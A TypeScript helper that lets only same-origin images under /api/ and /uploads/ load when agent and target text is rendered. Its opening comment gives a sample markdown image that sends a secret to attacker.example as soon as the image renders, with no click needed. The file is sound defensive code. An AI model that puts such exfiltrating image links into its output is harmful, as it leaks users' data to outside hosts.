// Images in agent and target text are fetched by the operator's browser as soon as
// they render, so ![x](https://attacker.example/?d=secret) would leak data without
// a click. Only same-origin images under /api/ and /uploads/ load.
const IMAGE_PATH = /^\/(?:api|uploads)\//;

// sameOriginImageSrc returns the same-origin path to load for an image source, or
// undefined when the image must not load. The returned value is the normalized path
// (dot segments resolved), so what is checked is what the browser fetches.
export function sameOriginImageSrc(src: string | undefined, origin: string | undefined): string | undefined {
  if (!src || src.includes("\\")) {
    return undefined;
  }
  const base = origin ?? "http://origin.invalid";
  let url: URL;
  try {
    url = new URL(src, base);
  } catch {
    return undefined;
  }
  if (
    url.origin !== new URL(base).origin ||
    url.username !== "" ||
    url.password !== "" ||
    !IMAGE_PATH.test(url.pathname) ||
    /%(?:2f|5c)/i.test(url.pathname)
  ) {
    return undefined;
  }
  return url.pathname + url.search + url.hash;
}
